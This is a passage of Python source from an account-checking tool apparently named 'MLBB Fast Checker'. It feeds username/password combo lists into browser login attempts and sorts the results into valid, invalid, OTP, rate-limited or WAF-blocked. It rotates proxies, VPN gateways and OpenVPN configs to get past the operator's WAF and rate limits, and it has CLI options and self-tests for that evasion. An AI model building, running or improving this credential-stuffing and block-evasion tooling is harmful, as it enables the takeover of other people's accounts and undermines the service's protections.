                                _w_rot_end = time.monotonic() + 4.0
                                while (
                                    time.monotonic() < _w_rot_end
                                    and _has_gw_slot_in_state(pool, rotating=True, dead=False)
                                    and _usable_gw_slot_count(pool) <= 1
                                    and not _VPNPOOL_CFG.get('api_lease_dead')
                                ):
                                    await asyncio.sleep(0.25)
                            else:
                                await asyncio.sleep(2.5)
                        _waf_rot_reason = 'waf_blocked' if _is_waf_blk else ('waf_f011' if _is_waf_f011 else 'waf')
                        if not await _recover_ctx(my_gen, waf_mode, target_tab=tab_idx, rotate_reason=_waf_rot_reason, force_respawn=_is_waf_blk):
                            raise RuntimeError(f"w{wid}_waf_rec:{_last_ctx_err}")
                        break
                    elif _should_req:
                        _is_hang_tmo = (err_msg == 'login_hang_timeout')
                        if vpn_coord and (kind == 'RATE' or err_msg == 'timeout_waiting_response'):
                            await vpn_coord.on_waf_or_rate(seen_vpn_ep, kind or err_msg, browser_state, stats)
                        _is_px_req = (_ret_pfx == '__px:' or bool(res_data.get('proxy_407')))
                        if cur_proxy_info and not res_data.get('proxy_407') and not _is_hang_tmo:
                            pk = _proxy_key(cur_proxy_info)
                            _is_px_force = err_msg in ('PROXY_HTTP_ERR', '407_TRAFFIC_EXHAUSTED')
                            _bump = 3 if _is_px_force else (2 if _ret_pfx == '__px:' else 1)
                            _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + _bump
                            if _PROXY_FAILS[pk] >= 3 and not _is_metered_slot_url(cur_proxy_info) and (_is_px_req or _usable_gw_slot_count(pool) > 1):
                                _maybe_rotate_vpnpool_slot(cur_proxy_info, force=_is_px_force, reason=('waf' if kind == 'RATE' else 'bad'))
                        combo_q.put_nowait((u, pw))
                        requeued = True
                        combo_q.task_done()
                        done_item = True
                        if my_gen == ctx_gen:
                            ctx_err_streak += 1
                        _req_mode = 'rotate' if (_is_hang_tmo or _is_px_req or kind == 'RATE' or _acct_retries[retry_key] >= 2 or ctx_err_streak >= 3) else 'waf_refresh'
                        if not await _recover_ctx(my_gen, _req_mode, target_tab=tab_idx, rotate_reason=('' if _is_hang_tmo else ('waf' if kind == 'RATE' else 'bad')), force_respawn=_is_hang_tmo):
                            raise RuntimeError(f"w{wid}_rate_rec:{_last_ctx_err}")
                        break
                    else:
                        _is_hang_tmo = (err_msg == 'login_hang_timeout')
                        _is_net_err = (not _is_hang_tmo) and any(k in err_low for k in ('timeout', 'timed_out', 'not_loaded', 'err_', 'reset', 'refused', 'aborted', 'socks', 'connection'))
                        if cur_proxy_info and _is_net_err:
                            pk = _proxy_key(cur_proxy_info)
                            _is_dom_miss = ('not_loaded' in err_low)
                            _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + (1 if _is_dom_miss else 2)
                            _err_thr = 5 if _is_dom_miss else 3
                            if _PROXY_FAILS[pk] >= _err_thr and not _is_metered_slot_url(cur_proxy_info) and ((not _is_dom_miss) or _usable_gw_slot_count(pool) > 1):
                                _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='bad')
                        if vpn_coord and _is_net_err:
                            await vpn_coord.on_waf_or_rate(seen_vpn_ep, err_msg[:20] or 'net_err', browser_state, stats)
                        if my_gen == ctx_gen:
                            ctx_err_streak += 1
                        err_mode = 'rotate' if (_is_hang_tmo or _acct_retries[retry_key] >= 2 or ctx_err_streak >= 3) else 'waf_refresh'
                        if not await _recover_ctx(my_gen, err_mode, target_tab=tab_idx, rotate_reason=('bad' if _is_net_err else ''), force_respawn=_is_hang_tmo):
                            raise RuntimeError(f"w{wid}_err_rec:{_last_ctx_err}")
            except BaseException:
                if not done_item and not requeued:
                    try:
                        combo_q.put_nowait((u, pw))
                    except Exception:
                        pass
                    try:
                        combo_q.task_done()
                    except Exception:
                        pass
                raise
        finally:
          if tab_idx == 0:
            async with ctx_cond:
                tab0_done = True
                ctx_cond.notify_all()

    tab_tasks = []
    try:
        if wid >= _PERF.target_workers:
            if not await _PERF.wait_for_slot(
                wid,
                lambda: (combo_q.pending <= 0 and getattr(combo_q, 'refill_eof', True)) or bool(wave_limit and _checked_plus_pending() >= wave_limit) or bool(vpn_coord and vpn_coord.ovpn_failed) or bool(_VPNPOOL_CFG.get('api_lease_dead')),
            ):
                return
        if is_metered_slot and wid > 0 and not (wave_limit and _checked_plus_pending() >= wave_limit):
            await asyncio.sleep(min(2.0, wid * 0.5))
        _boot_tries = 2 if is_metered_slot else 4
        _boot_ok = await _open_ready_ctx(max_tries=_boot_tries)
        if not _boot_ok:
            for _bw_try in range(1 if is_metered_slot else 3):
                if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                    return
                if wave_limit and _checked_plus_pending() >= wave_limit:
                    return
                await asyncio.sleep(2.0 * (_bw_try + 1))
                _boot_ok = await _open_ready_ctx(max_tries=_boot_tries, rotate_ip=True)
                if _boot_ok:
                    break
        if not _boot_ok:
            if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                return
            if not _TUI_ACTIVE: p_out(f"{c(RED)}[!] Worker {wid} failed startup ({_last_ctx_err}), retrying...{W}")
            if combo_q.pending > 0 or not getattr(combo_q, 'refill_eof', True):
                raise RuntimeError(f"w{wid}_boot:{_last_ctx_err}")
            return
        tab_tasks = [asyncio.create_task(_tab_loop(ti)) for ti in range(n_tabs)]
        # Run tabs independently without waiting for the slower tab in each context
        await asyncio.gather(*tab_tasks)
    except asyncio.CancelledError:
        for t in tab_tasks:
            if not t.done():
                t.cancel()
        await asyncio.gather(*tab_tasks, return_exceptions=True)
        raise
    except Exception as e:
        dbg(f"w{wid} worker crash: {e}")
        for t in tab_tasks:
            if not t.done():
                t.cancel()
        await asyncio.gather(*tab_tasks, return_exceptions=True)
        if combo_q.pending > 0 or not getattr(combo_q, 'refill_eof', True):
            raise
    finally:
        await _close_ctx()
        if worker_cache_dir:
            shutil.rmtree(worker_cache_dir, ignore_errors=True)

# ── Interactive CLI Menu (checker.js style) ──────────────────────────────────
def ask(label: str, default: str = '') -> str:
    global _IN_SYNC_PROMPT
    d = f" {c(GRAY)}[{default}]{W}" if default else ''
    _IN_SYNC_PROMPT = True
    try:
        v = input(f"  {c(CYAN)}{S_ASK}{W} {label}{d} {c(GRAY)}{S_YN}{W} ").strip().strip('"').strip("'")
    except EOFError:
        v = ''
    finally:
        _IN_SYNC_PROMPT = False
    return v or default

def ask_yn(label: str, default: str = 'y') -> bool:
    global _IN_SYNC_PROMPT
    while True:
        _IN_SYNC_PROMPT = True
        try:
            r = input(f"  {c(CYAN)}{S_YN}{W} {label} {c(GRAY)}(y/n){W}  {c(PURPLE)}{S_YN}{W} ").strip().lower()
        except EOFError:
            r = ''
        finally:
            _IN_SYNC_PROMPT = False
        if not r:
            return default in ('y', 'yes')
        if r in ('y', 'yes'):
            return True
        if r in ('n', 'no'):
            return False

def _count_ovpn_files(d: str) -> int:
    if not d or not os.path.isdir(d):
        return 0
    return sum(1 for fn in os.listdir(d) if fn.lower().endswith('.ovpn') and os.path.isfile(os.path.join(d, fn)))

def _has_ovpn_auth(d: str) -> bool:
    if any(os.path.isfile(os.path.join(d, fn)) for fn in ('auth.txt', '.auth', 'pass.txt', 'credentials.txt')):
        return True
    try:
        return any(fn.lower().endswith('.auth') and os.path.isfile(os.path.join(d, fn)) for fn in os.listdir(d))
    except OSError:
        return False

def _discover_ovpn_dirs(base_dir: str = BASE) -> list[tuple[str, str, int]]:
    """Discover folders containing *.ovpn (vpns/, vpns/<provider>/, and root subfolders such as vpn-proton/)."""
    out: list[tuple[str, str, int]] = []
    seen: set[str] = set()
    skip = {'input', 'output', '__pycache__'}
    def _add(label: str, path: str):
        ap = os.path.abspath(path)
        if ap in seen:
            return
        cnt = _count_ovpn_files(ap)
        if cnt > 0:
            seen.add(ap)
            out.append((label, ap, cnt))
    _add('vpns', os.path.join(base_dir, 'vpns'))
    try:
        top_entries = sorted(os.listdir(base_dir))
    except OSError:
        top_entries = []
    for name in top_entries:
        if name.startswith('.') or name in skip:
            continue
        p = os.path.join(base_dir, name)
        if not os.path.isdir(p):
            continue
        if name == 'vpns':
            try:
                for sub in sorted(os.listdir(p)):
                    if not sub.startswith('.'):
                        _add(f"vpns/{sub}", os.path.join(p, sub))
            except OSError:
                pass
        else:
            _add(name, p)
    return out

def _resolve_ovpn_dir_input(raw: str, base_dir: str = BASE) -> str:
    s = (raw or '').strip().strip('"').strip("'")
    if not s:
        return ''
    if os.path.isabs(s):
        return s
    in_base = os.path.join(base_dir, s)
    return in_base if os.path.isdir(in_base) else os.path.abspath(s)

def _detect_vps_hw() -> dict:
    """Quick detection of free CPU & RAM capacity (respects LXC/Docker cgroup limits)."""
    cpus = float(os.cpu_count() or 2)
    avail_mb = 2048.0
    total_mb = 2048.0
    swap_mb = 2048.0 if os.name == 'nt' else 0.0
    if os.name == 'nt':
        try:
            import ctypes
            class _MEMSTAT(ctypes.Structure):
                _fields_ = [
                    ('dwLength', ctypes.c_ulong), ('dwMemoryLoad', ctypes.c_ulong),
                    ('ullTotalPhys', ctypes.c_ulonglong), ('ullAvailPhys', ctypes.c_ulonglong),
                    ('ullTotalPageFile', ctypes.c_ulonglong), ('ullAvailPageFile', ctypes.c_ulonglong),
                    ('ullTotalVirtual', ctypes.c_ulonglong), ('ullAvailVirtual', ctypes.c_ulonglong),
                    ('ullAvailExtendedVirtual', ctypes.c_ulonglong),
                ]
            ms = _MEMSTAT()
            ms.dwLength = ctypes.sizeof(ms)
            if ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(ms)):
                total_mb = ms.ullTotalPhys / 1048576.0
                avail_mb = ms.ullAvailPhys / 1048576.0
        except Exception:
            pass
    else:
        try:
            with open('/proc/meminfo', 'r', encoding='utf-8', errors='ignore') as f:
                mi = {}
                for ln in f:
                    k, _, v = ln.partition(':')
                    num = v.strip().split()[0] if v.strip() else '0'
                    if num.isdigit():
                        mi[k] = int(num) / 1024.0
                if mi.get('MemTotal'):
                    total_mb = mi['MemTotal']
                avail_mb = mi.get('MemAvailable') or (mi.get('MemFree', 0) + mi.get('Buffers', 0) + mi.get('Cached', 0)) or total_mb
                swap_mb = mi.get('SwapTotal', 0.0)
        except Exception:
            pass
        # Respect cgroup limits (Proxmox LXC / Docker) if lower than /proc
        for c_max_p, c_cur_p in (
            ('/sys/fs/cgroup/memory.max', '/sys/fs/cgroup/memory.current'),
            ('/sys/fs/cgroup/memory/memory.limit_in_bytes', '/sys/fs/cgroup/memory/memory.usage_in_bytes'),
        ):
            try:
                if os.path.isfile(c_max_p):
                    raw_m = open(c_max_p, encoding='ascii').read().strip()
                    if raw_m.isdigit():
                        lim_mb = int(raw_m) / 1048576.0
                        if 64.0 < lim_mb < total_mb * 1.1:
                            total_mb = min(total_mb, lim_mb)
                            if os.path.isfile(c_cur_p):
                                cur_mb = int(open(c_cur_p, encoding='ascii').read().strip()) / 1048576.0
                                avail_mb = min(avail_mb, max(0.0, lim_mb - cur_mb))
                    break
            except Exception:
                pass
        try:
            if os.path.isfile('/sys/fs/cgroup/cpu.max'):
                parts = open('/sys/fs/cgroup/cpu.max', encoding='ascii').read().strip().split()
                if len(parts) == 2 and parts[0].isdigit() and parts[1].isdigit() and int(parts[1]) > 0:
                    cpus = min(cpus, max(0.5, int(parts[0]) / int(parts[1])))
            elif os.path.isfile('/sys/fs/cgroup/cpu/cpu.cfs_quota_us') and os.path.isfile('/sys/fs/cgroup/cpu/cpu.cfs_period_us'):
                q = int(open('/sys/fs/cgroup/cpu/cpu.cfs_quota_us', encoding='ascii').read().strip())
                p = int(open('/sys/fs/cgroup/cpu/cpu.cfs_period_us', encoding='ascii').read().strip())
                if q > 0 and p > 0:
                    cpus = min(cpus, max(0.5, q / p))
        except Exception:
            pass
    no_swap = (os.name != 'nt' and swap_mb < 64.0)
    ram_cap = max(1, int(max(0.0, avail_mb - (600.0 if no_swap else 450.0)) / (185.0 if no_swap else 160.0)))
    cpu_cap = max(2, int(round(cpus * 2.5)))
    hw_max = max(1, min(24, ram_cap, cpu_cap))
    if _PLAT['is_android']:
        hw_max = min(hw_max, 6)
    return {'cpus': round(cpus, 1), 'total_mb': int(total_mb), 'avail_mb': int(avail_mb), 'hw_max': hw_max, 'no_swap': no_swap}

def _read_linux_cpu_ticks() -> tuple[int, int] | None:
    """Read (total_ticks, steal_ticks) from Linux /proc/stat to detect oversubscribed VPS."""
    if os.name == 'nt':
        return None
    try:
        with open('/proc/stat', 'r', encoding='ascii', errors='ignore') as f:
            parts = f.readline().split()
        if len(parts) >= 9 and parts[0] == 'cpu':
            vals = [int(x) for x in parts[1:11] if x.isdigit()]
            if len(vals) >= 8:
                return sum(vals), vals[7]
    except Exception:
        pass
    return None

def _calc_auto_safe_cap(cpus: float, avail_mb: float, t1_js_ms: float, steal_pct: float = 0.0, no_swap: bool = False, per_ctx_mb: float = 0.0) -> int:
    """Compute safe worker limit based on real V8+DOM speed (ms), CPU steal, and swapless RAM."""
    res_mb, def_ctx_mb = (600.0, 185.0) if no_swap else (450.0, 160.0)
    eff_ctx_mb = float(per_ctx_mb) if per_ctx_mb > 0 else def_ctx_mb
    ram_cap = max(1, int(max(0.0, avail_mb - res_mb) / eff_ctx_mb)) if avail_mb > 0 else 8
    if steal_pct >= 10.0 or t1_js_ms >= 250.0:
        mult = 1.0   # slow DO / Xeon or oversubscribed host
    elif steal_pct >= 4.0 or t1_js_ms >= 175.0:
        mult = 1.5
    else:
        mult = 2.5   # modern EPYC / Ryzen
    cap = max(2, int(round(cpus * mult)))
    if _PLAT['is_android']:
        cap = min(cap, 6)
    elif (not _PLAT.get('is_win')) and cpus <= 4.0:
        cap = min(cap, 3)
    return max(1, min(24, ram_cap, cap))

async def _benchmark_vps_capacity(browser, hw: dict | None = None, choose_two_tab: bool = True, cdp_per_worker: bool = False) -> tuple[int, bool, int, str]:
    """Real Chromium benchmark (pure V8+DOM compute without sleep) + Linux steal + anti-OOM DO."""
    hw = hw or _detect_vps_hw()
    cpus = max(0.5, float(hw['cpus']))
    avail_mb = float(hw['avail_mb'])
    no_swap = bool(hw.get('no_swap', False))
    _per_ctx_mb = 520.0 if (_PLAT.get('is_win') and cdp_per_worker) else (340.0 if cdp_per_worker else 0.0)
    if browser is None:
        fallback_n = min(4, max(1, int(hw['hw_max'])))
        return fallback_n, False, fallback_n, f"CPU/RAM estimate: {cpus} vCPU · {avail_mb/1024:.1f} GB RAM -> {fallback_n}w"

    _WORK_JS = (
        "() => {"
        " const t0 = performance.now();"
        " const f = document.createElement('div');"
        " f.innerHTML = '<input type=\"text\"><input type=\"password\"><button>OK</button>';"
        " document.body.appendChild(f);"
        " let h = 2166136261, s = 'mlbb';"
        " for (let i = 0; i < 1200; i++) {"
        "   f.firstChild.value = String(i);"
        "   void f.offsetHeight;"
        "   s = btoa(s.slice(0, 16) + (h & 255));"
        "   for (let j = 0; j < 400; j++) h = Math.imul(h ^ ((i + j) & 255), 16777619);"
        " }"
        " return performance.now() - t0;"
        "}"
    )

    async def _one_probe() -> tuple[float, float]:
        c_tmp = None
        t_s = time.perf_counter()
        try:
            c_tmp = await asyncio.wait_for(browser.new_context(), timeout=8.0)
            p_tmp = await asyncio.wait_for(c_tmp.new_page(), timeout=6.0)
            js_ms = float(await asyncio.wait_for(p_tmp.evaluate(_WORK_JS), timeout=6.0) or 0.0)
            return time.perf_counter() - t_s, js_ms
        finally:
            if c_tmp is not None:
                try:
                    await asyncio.wait_for(c_tmp.close(), timeout=4.0)
                except Exception:
                    pass

    # Warmup context & measure single-context baseline (wall + pure V8/DOM ms)
    t1, t1_js = 0.45, 220.0
    try:
        dt_a, js_a = await _one_probe()
        dt_b, js_b = await _one_probe()
        t1 = max(0.08, min(dt_a, dt_b))
        t1_js = max(20.0, min(js_a, js_b))
    except Exception:
        pass

    safe_cap = _calc_auto_safe_cap(cpus, avail_mb, t1_js, steal_pct=0.0, no_swap=no_swap, per_ctx_mb=_per_ctx_mb)
    levels = sorted({v for v in (2, 4, 6, 8, 10, 12, 16, 20, safe_cap) if 2 <= v <= safe_cap}) or [1]

    best_n = 1
    best_tp = 1.0 / max(t1, 0.08)
    last_steal = 0.0
    ram_stop_mb = 520 if no_swap else 380

    for n in levels:
        st0 = _read_linux_cpu_ticks()
        t0 = time.perf_counter()
        res = await asyncio.gather(*(_one_probe() for _ in range(n)), return_exceptions=True)
        dt = max(0.05, time.perf_counter() - t0)
        st1 = _read_linux_cpu_ticks()
        if st0 and st1 and st1[0] > st0[0]:
            last_steal = max(0.0, (st1[1] - st0[1]) * 100.0 / (st1[0] - st0[0]))
            safe_cap = min(safe_cap, _calc_auto_safe_cap(cpus, avail_mb, t1_js, steal_pct=last_steal, no_swap=no_swap, per_ctx_mb=_per_ctx_mb))
            if n > safe_cap:
                break
        ok_res = [r for r in res if not isinstance(r, BaseException)]
        if len(ok_res) < n:
            break
        max_js = max((r[1] for r in ok_res), default=t1_js)
        tp = len(ok_res) / dt
        if dt > max(0.85 if n <= 4 else 0.55, t1 * (2.6 if n <= 4 else 2.2)) or max_js > max(260.0, t1_js * 2.0):
            break
        # At low concurrency (n<=4), Playwright context IPC serialization keeps tp flat even when CPU is idle.
        if n > 4 and tp < best_tp * 1.08:
            break
        if n <= 4 and tp < best_tp * 0.90:
            break
        if last_steal >= 10.0:
            break
        if _detect_vps_hw()['avail_mb'] < ram_stop_mb:
            break
        best_n, best_tp = n, tp

    slow_host = t1_js >= 240.0 or last_steal >= 8.0 or no_swap
    headroom_max = min(safe_cap, best_n + (1 if (safe_cap > best_n and slow_host) else (2 if safe_cap > best_n else 0)))
    _wsl_gpu = _has_wsl_d3d12_gpu()
    if _wsl_gpu:
        _wsl_cap_s = (os.environ.get('UFASPROXY_WSL_MAX_CTX') or '').strip()
        if cdp_per_worker or t1_js >= 95.0 or (_wsl_cap_s.isdigit() and int(_wsl_cap_s) > 0):
            _wsl_cap = int(_wsl_cap_s) if (_wsl_cap_s.isdigit() and int(_wsl_cap_s) > 0) else 2
            if cdp_per_worker and t1_js <= 200.0 and last_steal < 6.0 and safe_cap >= 2 and cpus >= 4.0 and avail_mb >= 2800:
                best_n = max(best_n, min(2, _wsl_cap))
            best_n = min(best_n, _wsl_cap)
            headroom_max = min(safe_cap, _wsl_cap, max(headroom_max, best_n))
    # Multi-tab (2-tab): disable 2-tab on <=4 vCPU Linux (CPU/IPC stalls hurt slider timing), and for cdp_per_worker prefer 1 tab/Chrome when >=2 contexts fit
    _can_two_t = bool(choose_two_tab and not (not _PLAT.get('is_win') and cpus <= 4.0) and t1_js <= 200.0 and last_steal < 6.0 and avail_mb >= 1400)
    two_t = False if (cdp_per_worker and best_n >= 2) else _can_two_t
    steal_str = f" steal:{last_steal:.0f}%" if last_steal >= 1.0 else ""
    tier = "slow/oversub" if (t1_js >= 250.0 or last_steal >= 10.0) else ("medium" if t1_js >= 175.0 else "fast")
    swap_str = " no-swap" if no_swap else ""
    summary = (
        f"Auto Worker: {cpus} vCPU ({tier}, V8:{int(t1_js)}ms{steal_str}) · "
        f"{avail_mb/1024:.1f}GB{swap_str} -> {best_n} ctx x {2 if two_t else 1} tab (max {headroom_max}w)"
    )
    return best_n, two_t, headroom_max, summary


_SMART_ROT_TS: dict[tuple[str, str], float] = {}

def _smart_rotate_proxy_pool(live_pool, browser_slots, reason: str = '') -> bool:
    """Rotate one worst non-metered idle proxy (tie-break least-recently rotated); recycle only if <=1 slot."""
    pool_list = list(live_pool or ())
    rot_set = _VPNPOOL_CFG.get('rotating') or set()
    if any((_proxy_key(px)[0] in rot_set or _proxy_key(px) in rot_set) for px in pool_list):
        return False
    now_t = time.monotonic()
    cd = _VPNPOOL_CFG.get('cooldown') or {}
    cands = [
        px for px in pool_list
        if not _is_metered_slot_url(px) and now_t >= cd.get(_proxy_key(px), 0.0)
    ]
    if not cands:
        return False
    worst = max(cands, key=lambda p: (_PROXY_FAILS.get(_proxy_key(p), 0), -_PROXY_LOAD.get(_proxy_key(p), 0), -_SMART_ROT_TS.get(_proxy_key(p), 0.0)))
    _SMART_ROT_TS[_proxy_key(worst)] = now_t
    _maybe_rotate_vpnpool_slot(worst, reason=reason)
    if len(pool_list) <= 1:
        for sl in (browser_slots or ()):
            sl['state']['force_recycle'] = True
    return True

# ── Main Entrypoint ──────────────────────────────────────────────────────────
async def async_main():
    global _ACTIVE_MAIN_LOOP, _ACTIVE_MAIN_TASK
    try:
        _ACTIVE_MAIN_LOOP = asyncio.get_running_loop()
        _ACTIVE_MAIN_TASK = asyncio.current_task()
    except RuntimeError:
        _ACTIVE_MAIN_LOOP = None
        _ACTIVE_MAIN_TASK = None
    pa = argparse.ArgumentParser(description='MLBB Fast Checker v9.0 VPN — Cross-Platform (Termux/Linux/Windows)')
    pa.add_argument('combo', nargs='?', default='')
    pa.add_argument('-c', '--combo', dest='combo_flag', type=str, default='', help='Combo file path (alternative positional combo)')
    pa.add_argument('-w', '--workers', type=str, default='', help='Worker count (1-30 or "auto" to benchmark VPS capacity)')
    pa.add_argument('--headless', dest='headless', action='store_true', default=None)
    pa.add_argument('--no-headless', dest='headless', action='store_false', default=None)
    pa.add_argument('--debug', action='store_true')
    pa.add_argument('--out', type=str, default='')
    pa.add_argument('--no-prompt', action='store_true')
    pa.add_argument('--proxy-file', type=str, default='')
    pa.add_argument('--no-proxy', action='store_true', default=False)
    pa.add_argument('--allow-direct', action='store_true', default=False, help='Explicitly permit direct host IP without proxy/VPN (off by default in --no-prompt)')
    pa.add_argument('--vpn-cmd', type=str, default='', help='Shell command to auto-rotate VPN on WAF/RATE')
    pa.add_argument('--vpn-api-url', type=str, default='', help='ufasproxy API proxy gateway URL (fallback prompt: UFASPROXY_URL)')
    pa.add_argument('--vpn-api-token', type=str, default='', help='ufasproxy gateway bearer token (env: UFASPROXY_TOKEN)')
    pa.add_argument('--vpn-ovpn-dir', type=str, default='', help='Folder containing *.ovpn files for OpenVPN auto-rotate (Windows/Linux)')
    pa.add_argument('--vpn-ovpn-auth', type=str, default='', help='OpenVPN auth file (2 lines: user & pass; default auto-detect auth.txt)')
    pa.add_argument('--skip-ovpn-test', action='store_true', help='Skip initial .ovpn test against Moonton API at startup')
    pa.add_argument('--retest-ovpn', action='store_true', help='Force re-test all .ovpn files (ignore 6h cache)')
    pa.add_argument('--test-ovpn-only', action='store_true', help='Test all .ovpn files against Moonton API then exit')
    pa.add_argument('--vpn-wait', action='store_true', help='Pause & wait for exit IP change during manual VPN switch')
    pa.add_argument('--vpn-waf-threshold', type=int, default=5, help='Consecutive WAF/RATE count before VPN pause/rotate')
    pa.add_argument('--waf-cooldown', type=float, default=25.0, help='VPN cooldown seconds when WAF threshold is reached')
    pa.add_argument('--vpn-rotate-every', type=int, default=0, help='Proactive VPN rotate/pause every N accounts')
    pa.add_argument('--no-vpn-ip-check', action='store_true', help='Skip VPN public IP check')
    pa.add_argument('--two-tab', dest='two_tab', action='store_true', default=None)
    pa.add_argument('--no-two-tab', dest='two_tab', action='store_false', default=None)
    pa.add_argument('--tabs', type=int, default=0, help='Tabs per context (1-6, 0=auto/follow --two-tab)')
    pa.add_argument('--browsers', type=int, default=0, help='Chromium browser processes for sharding (0=auto, 1-8)')
    pa.add_argument('--ascii', action='store_true', help='Force pure ASCII UI (no Unicode box drawing)')
    pa.add_argument('--status-json', type=str, default='', help='Write periodic progress & Smart Controller snapshot to JSON file')
    pa.add_argument('--induk-host', type=str, default='', help='Induk VPS hostname/IP for non-tunnel bypass route')
    pa.add_argument('--rotate-trigger', type=str, default='', help='Trigger file path for remote VPN rotation')
    pa.add_argument('--retest-proxies', action='store_true', help='Force proxy ping probe even for MT-verified gateway leases')
    pa.add_argument('--track-bytes', action='store_true', help='Enable CDP Network.enable byte metering (adds IPC overhead)')
    pa.add_argument('--selftest', action='store_true')
    args = pa.parse_args()
    args.combo = args.combo or args.combo_flag
    if args.proxy_file and (args.vpn_api_url or '').strip():
        pa.error("Choose only one: --proxy-file or --vpn-api-url")
    if args.no_proxy and not args.allow_direct:
        pa.error("--no-proxy exposes real host IP; pass --allow-direct explicitly if intended")

    # Selftest block
    if args.selftest:
        print("[*] Running built-in self-tests...")
        # 1. Crypto test
        assert decrypt_payload('52tIWV2NVCdzwLNUYKIrSbpalhAnYRFm8UIZ5iEyGXIL') != ''
        # 2. Classify test
        assert classify({'code': 0}) == 'VALID'
        assert classify({'code': False}) == 'UNKNOWN'
        assert classify({'code': 1002, 'message': 'PasswdError'}) == 'INVALID'
        assert classify({'code': 1086}) == 'OTP'
        assert classify({'code': 1036}) == 'RATE'
        assert classify(None) == 'WAF'
        assert classify({'__waf': True}) == 'WAF'
        # 3. Combo gen test
        names = load_names()
        assert len(names) >= 60
        u, _ = random_username(names)
        assert len(u) >= 2
        # 4. Proxy parse & Platform & VPN coordinator test
        p = parse_proxy('user:pass@1.2.3.4:8080')
        assert p and p['username'] == 'user'
        p2 = parse_proxy('1.2.3.4:8080:u2:p2')
        assert p2 and p2['username'] == 'u2'
        plat = _detect_platform()
        assert plat['tag'] in ('Windows', 'Termux-Native', 'Termux-Proot', 'Linux')
        vc = VpnCoordinator(waf_threshold=2, waf_cooldown=3.0, ip_check=False)
        assert vc.consec_waf_rate == 0 and vc.label() == 'VPN · Direct' and not vc.ovpn_started
        linux_cmd = vc._build_ovpn_cmd('/tmp/test.ovpn', 12345, is_win=False)
        assert linux_cmd.index('--ignore-unknown-option') < linux_cmd.index('--config')
        assert vc._parse_linux_default_route("default via 10.0.0.1 dev tun0\ndefault via 192.168.1.1 dev eth0 proto static\n") == ('eth0', '192.168.1.1')
        import tempfile
        with tempfile.TemporaryDirectory() as _td:
            vc.ovpn_dir = _td
            _fp = os.path.join(_td, 'a.ovpn')
            open(_fp, 'w').write('client\n')
            vc._save_probe_cache({
                'a.ovpn': {'sig': vc._ovpn_sig(_fp), 'ts': time.time(), 'ok': True, 'ms': 123},
                'stale.ovpn': {'sig': [1, 1], 'ts': time.time() - 30000.0, 'ok': True, 'ms': 50},
            })
            _lc = vc._load_probe_cache(ttl_s=21600.0)
            assert 'a.ovpn' in _lc and 'stale.ovpn' not in _lc
            for _pd in ('vpns', 'vpn-proton', 'vpn-surfshark', 'vpns/hma'):
                _pdir = os.path.join(_td, *_pd.split('/'))
                os.makedirs(_pdir, exist_ok=True)
                open(os.path.join(_pdir, 'node.ovpn'), 'w').write('client\n')
            _disc = _discover_ovpn_dirs(_td)
            assert [lbl for lbl, _, _ in _disc] == ['vpns', 'vpn-proton', 'vpn-surfshark', 'vpns/hma'], _disc
        vc.ovpn_dir = ''
        # 5. Smart stability: UDP-first + group cooldown, intermittent WAF & persistent session_peak auto-heal
        vc.ovpn_files = ['mm_udp.ovpn', 'mm_tcp.ovpn', 'sg_tcp.ovpn', 'sg_udp.ovpn']
        vc.ovpn_idx = 0
        vc.cur_ovpn_cfg = 'mm_udp.ovpn'
        vc._penalize_current_ovpn()
        assert vc._pick_next_ovpn() == 'sg_udp.ovpn'
        vc.consec_waf_rate = 0
        vc._recent_outcomes.clear()
        for idx_o in range(16):
            if idx_o in (3, 7, 11):
                vc.record_ok()
            else:
                vc.consec_waf_rate = 0
                vc._recent_outcomes.append(False)
        assert vc._waf_tripped(), "Intermittent WAF (81%) must trip rotation even if record_ok resets consec_waf_rate"
        sd_t = _SpeedDetector()
        sd_t.reset(now_t=100.0)
        for i in range(60):
            sd_t.mark_check(now_t=100.0 + i * 0.34)
        assert sd_t.session_peak >= 2.5
        for k_r in range(5):
            sd_t.resume(now_t=125.0 + k_r)
        assert sd_t.session_peak >= 2.5
        for i in range(12):
            sd_t.mark_check(now_t=140.0 + i * 1.0)
        sd_t.record_stall('waf', 4.0, now_t=151.0)
        assert not sd_t.should_auto_heal(now_t=145.0)[0]
        assert sd_t.should_auto_heal(now_t=161.0)[0]
        _hw = _detect_vps_hw()
        assert _hw['cpus'] > 0 and _hw['total_mb'] > 0
        # Accurate DO CPU/RAM guard: slow Xeon (t1_js=310ms) or steal >=10% capped <=4 workers on 4 vCPU
        assert _calc_auto_safe_cap(4.0, 2200.0, 310.0, steal_pct=0.0, no_swap=True) <= 4
        assert _calc_auto_safe_cap(4.0, 8192.0, 120.0, steal_pct=12.0) <= 4
        _exp_safe_4c = 6 if _PLAT['is_android'] else (10 if _PLAT.get('is_win') else 3)
        assert _calc_auto_safe_cap(4.0, 8192.0, 120.0, steal_pct=0.0) == _exp_safe_4c
        class _FakePage:
            async def evaluate(self, js):
                await asyncio.sleep(0.02)
                return 120.0
        class _FakeCtx:
            async def new_page(self): return _FakePage()
            async def close(self): return None
        class _FakeBrowser:
            async def new_context(self): return _FakeCtx()
        _bw, _b2t, _bhmax, _bmsg = await _benchmark_vps_capacity(_FakeBrowser(), hw={'cpus': 4.0, 'total_mb': 8192, 'avail_mb': 6000, 'hw_max': 10, 'no_swap': False}, choose_two_tab=True)
        assert 1 <= _bw <= _bhmax <= 10 and 'Auto Worker:' in _bmsg
        # 6. Unified SmartController brain (no worker scale-down, adaptive timeout, plateau calibration, node reputation)
        sc = SmartController()
        sc.reset(now_t=100.0)
        sc.configure_workers(min_w=2, start_w=6, max_w=10, auto_scale=True, now_t=100.0)
        assert sc.adaptive_wait_s(False) == 5.0 and sc.adaptive_wait_s(True) == 10.5
        for _ in range(10):
            sc.on_outcome('OK', resp_dt=2.0, now_t=105.0)
        assert 6.5 <= sc.adaptive_wait_s(True) <= 7.5
        # Low RAM recycles Chromium instead of scaling down workers
        act, _ = sc.decide_action(avail_mb=300.0, can_rotate_vpn=True, ctx_age=10, is_recycling=False, now_t=125.0)
        assert act == 'RECYCLE_BROWSER' and sc.target_workers == 6, (act, sc.target_workers)
        sc.last_heal_t = 125.0
        for i_c in range(30):
